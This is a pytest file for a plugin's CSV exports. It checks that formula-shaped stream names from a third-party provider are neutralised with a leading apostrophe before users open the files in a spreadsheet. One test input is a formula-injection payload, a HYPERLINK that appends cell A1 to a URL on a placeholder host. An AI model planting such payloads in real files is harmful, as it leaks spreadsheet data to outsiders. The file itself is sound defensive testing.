"""Formula shaped text in the CSVs this plugin writes to /data/exports.

Stream names come from the M3U provider, a third party, and the exports copy
them into cells. The user guide tells people to import these files into a
spreadsheet, and a cell starting with =, +, - or @ can then be read as a
formula, depending on the application and its import settings. The HTML
report's own CSV download already neutralised such cells; the exports did not.

Each test writes a real export and parses it back into cells, so what is pinned
is what a spreadsheet import would see.
"""
import csv
import io
import logging

import pytest

from Lineuparr import plugin as plugin_module
from Lineuparr import reports
from Lineuparr.plugin import Plugin

LOGGER = logging.getLogger("test_csv_export_formulas")
FIELDS = ["Channel", "Number", "Score", "Best Match"]


def _export(monkeypatch, tmp_path, rows, settings=None):
    monkeypatch.setattr(plugin_module.PluginConfig, "EXPORTS_DIR", str(tmp_path))
    path = Plugin.__new__(Plugin)._export_csv(
        "lineuparr_match_test.csv", rows, FIELDS, LOGGER, settings or {},
        action_name="Apply Stream Match Only")
    assert path
    with open(path, encoding="utf-8", newline="") as f:
        text = f.read()
    lines = text.split("\r\n")
    preamble = 0
    while lines[preamble].startswith("#"):
        preamble += 1
    table = list(csv.reader(io.StringIO("\r\n".join(lines[preamble:]), newline="")))
    return lines[:preamble], table


def _cells(monkeypatch, tmp_path, best_match, **extra):
    row = {"Channel": "CNN", "Number": 1, "Score": 90, "Best Match": best_match, **extra}
    _, table = _export(monkeypatch, tmp_path, [row])
    assert table[0] == FIELDS
    return dict(zip(FIELDS, table[1]))


@pytest.mark.parametrize("name", [
    '=HYPERLINK("http://example.invalid/?x="&A1,"CNN HD")',
    "+1+1",
    "-1+1",
    "@SUM(A1:A2)",
    "\t=1+1",
    "\r=1+1",
    "\n=1+1",
])
def test_a_formula_shaped_stream_name_reaches_the_file_as_text(monkeypatch, tmp_path, name):
    assert _cells(monkeypatch, tmp_path, name)["Best Match"] == "'" + name


@pytest.mark.parametrize("name", [
    "CNN HD",
    "Disney Channel (W)",
    "ESPN-2 HD",
    "Télé-Québec",
    "日本テレビ",
    "ESPN, Inc.",
    'The "Q" Network',
    "CNN\nHD",
    "",
])
def test_an_ordinary_stream_name_reaches_the_file_unchanged(monkeypatch, tmp_path, name):
    assert _cells(monkeypatch, tmp_path, name)["Best Match"] == name


def test_numbers_and_empty_cells_are_left_as_they_are(monkeypatch, tmp_path):
    _, table = _export(monkeypatch, tmp_path, [
        {"Channel": "CNN", "Number": -3, "Score": 87, "Best Match": None},
        {"Channel": "ESPN", "Number": 2.5, "Score": 0, "Best Match": "ESPN"},
    ])
    assert table[1] == ["CNN", "-3", "87", ""]
    assert table[2] == ["ESPN", "2.5", "0", "ESPN"]


def test_the_rows_the_caller_passed_keep_their_text(monkeypatch, tmp_path):
    row = {"Channel": "=CNN", "Number": 1, "Score": 90, "Best Match": "=CNN HD"}
    before = dict(row)
    _export(monkeypatch, tmp_path, [row])
    assert row == before


def test_every_cell_of_every_row_is_covered(monkeypatch, tmp_path):
    _, table = _export(monkeypatch, tmp_path, [
        {"Channel": "=A", "Number": "+1", "Score": "-1", "Best Match": "@B"},
        {"Channel": "@C", "Number": 7, "Score": 70, "Best Match": "=D"},
    ])
    assert table[1] == ["'=A", "'+1", "'-1", "'@B"]
    assert table[2] == ["'@C", "7", "70", "'=D"]


def test_the_report_download_guards_the_same_characters():
    for lead in ("=", "+", "-", "@", "\t", "\r", "\n"):
        assert reports._csv_safe(lead + "1+1") == "'" + lead + "1+1"
    assert reports._csv_safe("CNN HD") == "CNN HD"
